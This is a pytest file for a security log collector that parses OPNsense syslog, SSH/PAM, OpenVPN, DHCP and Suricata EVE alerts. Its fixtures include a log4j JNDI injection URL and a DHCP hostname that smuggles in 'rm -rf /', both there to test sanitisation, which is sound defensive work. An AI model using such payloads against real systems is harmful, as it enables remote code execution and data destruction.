"""OPNsense over syslog, and the shared Suricata EVE alert mapping.

The fixtures follow the message texts in the OPNsense core sources and OpenSSH;
addresses come from RFC 5737 and RFC 3849.
"""

from __future__ import annotations

import json
from datetime import UTC, datetime
from typing import Any

import pytest

from teufelsberg.collectors.opnsense.plugin import OPNsenseCollector
from teufelsberg.ingest.syslog import header
from teufelsberg.plugins.api import EventIn, ObservationIn, PayloadError
from teufelsberg.plugins.eve import alert_event
from teufelsberg.plugins.registry import load_plugin

NOW = datetime(2026, 11, 25, 15, 0, tzinfo=UTC)
ALERT: dict[str, Any] = {
    "timestamp": "2026-11-25T16:43:28.123456+0100",
    "flow_id": 1234567890,
    "in_iface": "vtnet0",
    "event_type": "alert",
    "src_ip": "203.0.113.7",
    "src_port": 40000,
    "dest_ip": "192.0.2.10",
    "dest_port": 80,
    "proto": "TCP",
    "app_proto": "http",
    "community_id": "1:abc=",
    "alert": {
        "action": "allowed",
        "gid": 1,
        "signature_id": 2034647,
        "rev": 3,
        "signature": "ET EXPLOIT Apache log4j RCE Attempt from 203.0.113.7",
        "category": "Attempted Administrator Privilege Gain",
        "severity": 1,
        "metadata": {"attack_target": ["Server"]},
    },
    "http": {
        "hostname": "www.example.com",
        "url": "/?x=${jndi:ldap://203.0.113.7/a}",
        "http_user_agent": "curl/8.0",
    },
}


def syslog(app: str, text: str, *, pid: str = "-") -> bytes:
    return f"<38>1 2026-11-25T15:43:28+00:00 fw.example.net {app} {pid} - - {text}".encode()


def parse(raw: bytes) -> list[EventIn]:
    return OPNsenseCollector().parse_syslog(header.parse(raw))


def test_registered_as_a_syslog_firewall() -> None:
    plugin = load_plugin("opnsense")
    assert plugin.mode == "syslog"
    assert plugin.source_class == "firewall"
    assert not plugin.default_store_raw


def test_eve_alert_mapping() -> None:
    event = alert_event(ALERT, NOW)
    assert event is not None
    assert event.type == "suricata.attempted_administrator_privilege_gain"
    assert event.category == "network"
    assert event.severity == 70
    assert event.actor == "203.0.113.7"
    assert event.target == "www.example.com"
    assert event.observed_at == datetime(2026, 11, 25, 15, 43, 28, 123456, tzinfo=UTC)
    attrs = event.attributes
    assert attrs["url"] == "/"  # the query string is dropped
    assert "203.0.113.7" not in str(attrs)
    assert "http_user_agent" not in attrs
    assert attrs["category"] == "Attempted Administrator Privilege Gain"
    assert "blocked" not in attrs


@pytest.mark.parametrize(("priority", "severity"), [(2, 50), (3, 30), (4, 10), (None, 30)])
def test_eve_priorities(priority: int | None, severity: int) -> None:
    record = {**ALERT, "alert": {**ALERT["alert"], "severity": priority, "action": "blocked"}}
    event = alert_event(record, NOW)
    assert event is not None
    assert event.severity == severity
    assert event.attributes["blocked"] is True


def test_eve_other_records_and_bad_values() -> None:
    assert alert_event({"event_type": "flow", "src_ip": "192.0.2.1"}, NOW) is None
    assert alert_event({"event_type": "alert", "alert": "x"}, NOW) is None
    record = {**ALERT, "timestamp": "yesterday", "src_ip": "not an address", "http": "x"}
    event = alert_event(record, NOW)
    assert event is not None
    assert event.observed_at == NOW
    assert event.actor is None
    assert event.target is None


def test_suricata_eve_over_syslog() -> None:
    [event] = parse(syslog("suricata", json.dumps(ALERT), pid="1234"))
    assert event.type == "suricata.attempted_administrator_privilege_gain"
    assert event.attributes["device"] == "fw.example.net"
    flow = json.dumps({"event_type": "flow", "src_ip": "192.0.2.1"})
    assert parse(syslog("suricata", flow)) == []
    classic = "[1:2034647:3] ET EXPLOIT [Priority: 1] {TCP} 203.0.113.7:4000 -> 192.0.2.10:80"
    assert parse(syslog("suricata", classic)) == []


def test_web_gui_failure_takes_the_last_address() -> None:
    text = "/index.php: Web GUI authentication error for 'admin' from 203.0.113.9"
    [event] = parse(syslog("audit", text))
    assert event.type == "opnsense.gui_login_failed"
    assert event.category == "authentication"
    assert event.actor == "203.0.113.9"
    assert event.personal == {"username": "admin"}
    forged = "/index.php: Web GUI authentication error for 'x' from 192.0.2.66' from 203.0.113.9"
    [event] = parse(syslog("audit", forged))
    assert event.actor == "203.0.113.9"  # the address OPNsense appended, not the typed one


def test_audit_messages() -> None:
    changed = (
        "user root changed configuration to /conf/backup/config-1795620000.1234.xml in "
        "/api/firewall/filter/set?x=1 /api/firewall/filter/set made changes"
    )
    [config] = parse(syslog("audit", changed))
    assert config.type == "opnsense.config_changed"
    assert config.severity == 20
    assert config.personal == {"username": "root"}
    assert config.attributes["page"] == "/api/firewall/filter/set"
    [reboot] = parse(syslog("audit", "[Firmware] User root executed a reboot"))
    assert reboot.type == "opnsense.device_rebooted"
    [denied] = parse(syslog("audit", "uri /ui/firewall/alias not accessible for user bob"))
    assert denied.type == "opnsense.page_denied"
    assert denied.personal == {"username": "bob"}
    ok = "/index.php: Successful login for user 'root' from: 192.0.2.5"
    assert parse(syslog("audit", ok)) == []


def test_ssh_and_lockout() -> None:
    [invalid] = parse(syslog("sshd", "Invalid user oracle from 2001:db8::5 port 52345"))
    assert invalid.type == "opnsense.ssh_invalid_user"
    assert invalid.actor == "2001:db8::5"
    assert invalid.personal == {"username": "oracle"}
    duplicate = "Failed password for invalid user oracle from 2001:db8::5 port 52345 ssh2"
    assert parse(syslog("sshd", duplicate)) == []
    [failed] = parse(syslog("sshd", "Failed password for root from 203.0.113.4 port 4022 ssh2"))
    assert failed.type == "opnsense.ssh_login_failed"
    assert failed.attributes["method"] == "password"
    assert parse(syslog("sshd", "Accepted publickey for root from 192.0.2.5 port 1 ssh2")) == []
    text = "lockout 203.0.113.4 [using table sshlockout] after 5 attempts"
    [lock] = parse(syslog("lockout_handler", text))
    assert lock.type == "opnsense.lockout"
    assert lock.severity == 60
    assert lock.actor == "203.0.113.4"
    assert lock.attributes["attempts"] == 5


@pytest.mark.parametrize("app", ["sshd-session", "sshd"])
def test_ssh_logins_through_pam(app: str) -> None:
    """OPNsense 26: OpenSSH 9.8 and later sign people in with sshd-session, through PAM."""
    said = "error: PAM: Authentication error for illegal user oracle from 203.0.113.4"
    [invalid] = parse(syslog(app, said))
    assert invalid.type == "opnsense.ssh_invalid_user"
    assert invalid.severity == 30
    assert invalid.actor == "203.0.113.4"
    assert invalid.personal == {"username": "oracle"}
    assert "oracle" not in str(invalid.attributes)
    [failed] = parse(syslog(app, "error: PAM: Authentication error for root from 2001:db8::5"))
    assert failed.type == "opnsense.ssh_login_failed"
    assert failed.actor == "2001:db8::5"
    assert failed.personal == {"username": "root"}
    # the same attempt, said again: counted once
    again = "Failed keyboard-interactive/pam for root from 2001:db8::5 port 52345 ssh2"
    assert parse(syslog(app, again)) == []


def test_a_typed_address_is_not_the_actor_of_a_pam_error() -> None:
    said = "error: PAM: Authentication error for illegal user x from 192.0.2.66 from 203.0.113.9"
    [event] = parse(syslog("sshd-session", said))
    assert event.actor == "203.0.113.9"
    assert event.personal == {"username": "x from 192.0.2.66"}


def test_other_pam_and_audit_lines_are_filtered() -> None:
    for app, said in (
        ("sshd-session", "error: PAM: pam_open_session(): Authentication error"),
        ("sshd-session", "Accepted keyboard-interactive/pam for root from 192.0.2.5 port 1 ssh2"),
        (
            "audit",
            "user root could not authenticate for sshd. "
            "[using OPNsense\\Auth\\Services\\System + OPNsense\\Auth\\Local] at -",
        ),
    ):
        assert parse(syslog(app, said)) == [], said


def test_openvpn_failure() -> None:
    text = "203.0.113.20:51234 TLS Auth Error: Auth Username/Password verification failed for peer"
    [event] = parse(syslog("openvpn_server1", text))
    assert event.type == "opnsense.openvpn_auth_failed"
    assert event.actor == "203.0.113.20"
    script = "user 'carol' could not authenticate."
    assert parse(syslog("openvpn", script)) == []


def test_packet_logs_and_unknown_programs_are_filtered() -> None:
    pf = "96,,,0,vtnet0,match,block,in,4,0x0,,64,0,0,DF,6,tcp,60,203.0.113.4,192.0.2.1,4000,22,0,S"
    assert parse(syslog("filterlog", pf)) == []
    assert parse(syslog("dhcpd", "DHCPACK on 192.0.2.50")) == []


def test_a_message_without_a_program_is_rejected() -> None:
    with pytest.raises(PayloadError) as err:
        parse(b"just a body")
    assert err.value.code == "no_program"


def test_rfc3164_header_works_too() -> None:
    raw = b"<38>Nov 25 15:43:28 fw sshd[123]: Invalid user test from 203.0.113.4 port 1"
    [event] = parse(raw)
    assert event.type == "opnsense.ssh_invalid_user"


# --- DHCP leases: inventory observations (ADR 0035) -------------------------------------------


def _leases(raw: bytes) -> list[tuple[str, str | None, str | None]]:
    found = OPNsenseCollector().parse_syslog(header.parse(raw))
    assert all(isinstance(o, ObservationIn) for o in found)
    return [(o.ip, o.mac, o.hostname) for o in found if isinstance(o, ObservationIn)]


def test_dnsmasq_dhcpd_and_kea_leases() -> None:
    dnsmasq = "DHCPACK(igb1) 192.0.2.50 00:11:22:33:44:55 laptop-anna"
    assert _leases(syslog("dnsmasq-dhcp", dnsmasq)) == [
        ("192.0.2.50", "00:11:22:33:44:55", "laptop-anna")
    ]
    assert _leases(syslog("dnsmasq", "1234567 " + dnsmasq.removesuffix(" laptop-anna"))) == [
        ("192.0.2.50", "00:11:22:33:44:55", None)
    ]
    dhcpd = "DHCPACK on 192.0.2.51 to 00:11:22:33:44:66 (NAS) via igb1"
    assert _leases(syslog("dhcpd", dhcpd)) == [("192.0.2.51", "00:11:22:33:44:66", "nas")]
    kea = (
        "INFO  [kea-dhcp4.leases/1234.140] DHCP4_LEASE_ALLOC [hwtype=1 00:11:22:33:44:77], "
        "cid=[no info], tid=0x1a2b3c4d: lease 192.0.2.52 has been allocated for 4000 seconds"
    )
    assert _leases(syslog("kea-dhcp4", kea)) == [("192.0.2.52", "00:11:22:33:44:77", None)]


def test_other_dhcp_lines_and_hostile_names() -> None:
    assert _leases(syslog("dnsmasq-dhcp", "DHCPDISCOVER(igb1) 00:11:22:33:44:55")) == []
    assert _leases(syslog("dhcpd", "DHCPREQUEST for 192.0.2.50 from 00:11:22:33:44:55")) == []
    weird = "DHCPACK on 192.0.2.53 to 00:11:22:33:44:88 (a;rm -rf /) via igb1"
    assert _leases(syslog("dhcpd", weird)) == [("192.0.2.53", "00:11:22:33:44:88", None)]
    multicast = "DHCPACK(igb1) 192.0.2.54 01:00:5e:00:00:01 x"
    assert _leases(syslog("dnsmasq-dhcp", multicast)) == [("192.0.2.54", None, "x")]
